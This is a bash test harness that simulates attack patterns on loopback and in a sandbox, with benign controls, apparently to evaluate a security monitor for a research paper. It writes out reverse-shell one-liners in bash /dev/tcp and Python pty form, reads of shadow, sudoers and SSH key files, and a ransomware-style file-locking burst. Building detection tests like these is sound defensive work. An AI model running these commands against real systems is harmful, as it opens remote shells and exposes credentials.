#!/usr/bin/env bash
# tests/attack_scenarios/run_scenarios.sh
#
# Runs HARMLESS simulations of attack patterns (plus benign controls) and logs the
# time window of each one to scenarios.jsonl. evaluate.py then joins that file with
# your triage.jsonl to build the results table for the paper.
#
# Safety: every network target is loopback (127.0.0.x) and every file touched lives in
# $SANDBOX or /tmp. Still, run this on your own machine or a VM, never on a shared server.
#
# Usage:
#   Terminal 1:  sudo python3 src/monitor.py          (monitor running as root)
#   Terminal 2:  bash tests/attack_scenarios/run_scenarios.sh            # all scenarios
#                bash tests/attack_scenarios/run_scenarios.sh exec_from_tmp benign_curl_https
#                bash tests/attack_scenarios/run_scenarios.sh --list   # names and labels
#   Then:        python3 tests/evaluate.py --triage triage.jsonl --scenarios scenarios.jsonl
#
# Don't type other commands in other terminals while it runs: evaluate.py matches
# triage records to scenarios by time window, so background activity adds noise.

set -u
if [ "${1:-}" = "--list" ]; then
  grep -E '^run [a-z_]+ +(malicious|variant|benign) ' "$0" | awk '{print $2, $3}'
  exit 0
fi

SANDBOX="${SANDBOX:-$HOME/atk_sandbox}"
OUT="${OUT:-scenarios.jsonl}"
SETTLE="${SETTLE:-12}"     # seconds to wait after each scenario for async LLM triage
mkdir -p "$SANDBOX"
ONLY=("$@")   # optional scenario names to run; empty = all
# A full run starts a fresh results file; a partial run appends, and readers
# use the latest window per scenario name.
[ ${#ONLY[@]} -eq 0 ] && : > "$OUT"

now() { date +%s.%N; }

wanted() {  # wanted <name>  -> true if no filter given or name is in it
  [ ${#ONLY[@]} -eq 0 ] && return 0
  local n; for n in "${ONLY[@]}"; do [ "$n" = "$1" ] && return 0; done
  return 1
}

run() {  # run <name> <label: malicious|variant|benign> <function>
  local name="$1" label="$2" fn="$3" s e
  wanted "$name" || return 0
  echo ">>> [$label] $name"
  s=$(now)
  "$fn"
  sleep "$SETTLE"
  e=$(now)
  printf '{"name":"%s","label":"%s","start":%s,"end":%s}\n' "$name" "$label" "$s" "$e" >> "$OUT"
}

start_listener() {  # start_listener <port>  -> sets LP to the listener's pid
  python3 - "$1" <<'PY' &
import socket, sys
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", int(sys.argv[1])))
s.listen(1)
s.settimeout(10)
try:
    c, _ = s.accept()
    c.settimeout(3)
    try:
        c.recv(1024)
    except Exception:
        pass
except Exception:
    pass
PY
  LP=$!
  sleep 1
}

# ------------------------------------------------------------ malicious ----
sc_reverse_shell() {          # bash /dev/tcp pattern + suspicious port 4444 (loopback)
  start_listener 4444
  timeout 4 bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' </dev/null >/dev/null 2>&1 || true
  kill "$LP" 2>/dev/null; wait "$LP" 2>/dev/null || true
}

sc_webserver_shell() {        # a process whose comm is "nginx" spawns a shell
  cp /bin/bash "$SANDBOX/nginx"
  "$SANDBOX/nginx" -c 'sh -c "id; whoami"; sleep 0.2' >/dev/null 2>&1
  rm -f "$SANDBOX/nginx"
}

sc_exec_from_tmp() {          # binary executed out of /tmp
  cp /bin/echo /tmp/payload_atk
  /tmp/payload_atk hello >/dev/null
  rm -f /tmp/payload_atk
}

sc_sensitive_files() {        # attempts to open credential files (denied if not root, but the open is observed)
  cat /etc/shadow >/dev/null 2>&1
  cat /root/.ssh/authorized_keys >/dev/null 2>&1
  cat /etc/sudoers >/dev/null 2>&1
  true
}

sc_cryptominer_name() {       # process literally named xmrig (just sleeps, no mining)
  cp /bin/sleep "$SANDBOX/xmrig"
  "$SANDBOX/xmrig" 3
  rm -f "$SANDBOX/xmrig"
}

sc_ransomware_burst() {       # mass create / read / delete of files in a sandbox dir
  local d="$SANDBOX/victim" i f
  rm -rf "$d"; mkdir -p "$d"
  for i in $(seq 1 300); do echo "data $i" > "$d/file_$i.txt"; done
  for f in "$d"/*.txt; do cat "$f" > "$f.locked"; rm -f "$f"; done
  rm -rf "$d"
}

sc_port_scan() {              # connects to 10 different loopback addresses
  python3 - <<'PY'
import socket
for i in range(2, 12):
    s = socket.socket(); s.settimeout(0.2)
    try:
        s.connect((f"127.0.0.{i}", 9))
    except Exception:
        pass
    s.close()
PY
}

# ------------------------------- variants the rules were NOT written around ----
sc_variant_renamed_miner() {  # same idea as xmrig but with an innocent-looking name
  cp /bin/sleep "$SANDBOX/kworker-helper"
  "$SANDBOX/kworker-helper" 3
  rm -f "$SANDBOX/kworker-helper"
}

sc_variant_python_pty() {     # python reverse-shell style on a non-suspicious port (loopback)
  start_listener 8081
  timeout 4 python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("127.0.0.1",8081));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/sh")' </dev/null >/dev/null 2>&1 || true
  kill "$LP" 2>/dev/null; wait "$LP" 2>/dev/null || true
}

# --------------------------------------------------------------- benign ----
sc_benign_ls_ps() {           # reads /etc/passwd via name lookups
  ls -l /etc >/dev/null
  id >/dev/null
  ps aux >/dev/null
}

sc_benign_grep() {            # many file opens, read-only
  grep -rl "import" /usr/lib/python3 2>/dev/null | head -n 40 >/dev/null
}

sc_benign_exec_loop() {       # many short-lived execs, like a build script
  local i
  for i in $(seq 1 20); do /bin/true; done
}

sc_benign_curl() {            # ordinary outbound HTTPS
  curl -s -o /dev/null --max-time 5 https://example.com || true
}

sc_benign_tools() {
  git --version >/dev/null 2>&1
  python3 --version >/dev/null 2>&1
  true
}

# ----------------------------------------------------------------- main ----
run reverse_shell_devtcp      malicious sc_reverse_shell
run webserver_spawns_shell    malicious sc_webserver_shell
run exec_from_tmp             malicious sc_exec_from_tmp
run sensitive_file_access     malicious sc_sensitive_files
run cryptominer_named_xmrig   malicious sc_cryptominer_name
run ransomware_burst          malicious sc_ransomware_burst
run port_scan_fanout          malicious sc_port_scan

run variant_renamed_miner     variant   sc_variant_renamed_miner
run variant_python_pty_shell  variant   sc_variant_python_pty

run benign_ls_ps              benign    sc_benign_ls_ps
run benign_grep_recursive     benign    sc_benign_grep
run benign_exec_loop          benign    sc_benign_exec_loop
run benign_curl_https         benign    sc_benign_curl
run benign_dev_tools          benign    sc_benign_tools

rm -rf "$SANDBOX"
echo
echo "Done. Scenario windows saved to $OUT"
echo "Next: python3 tests/evaluate.py --triage triage.jsonl --scenarios $OUT"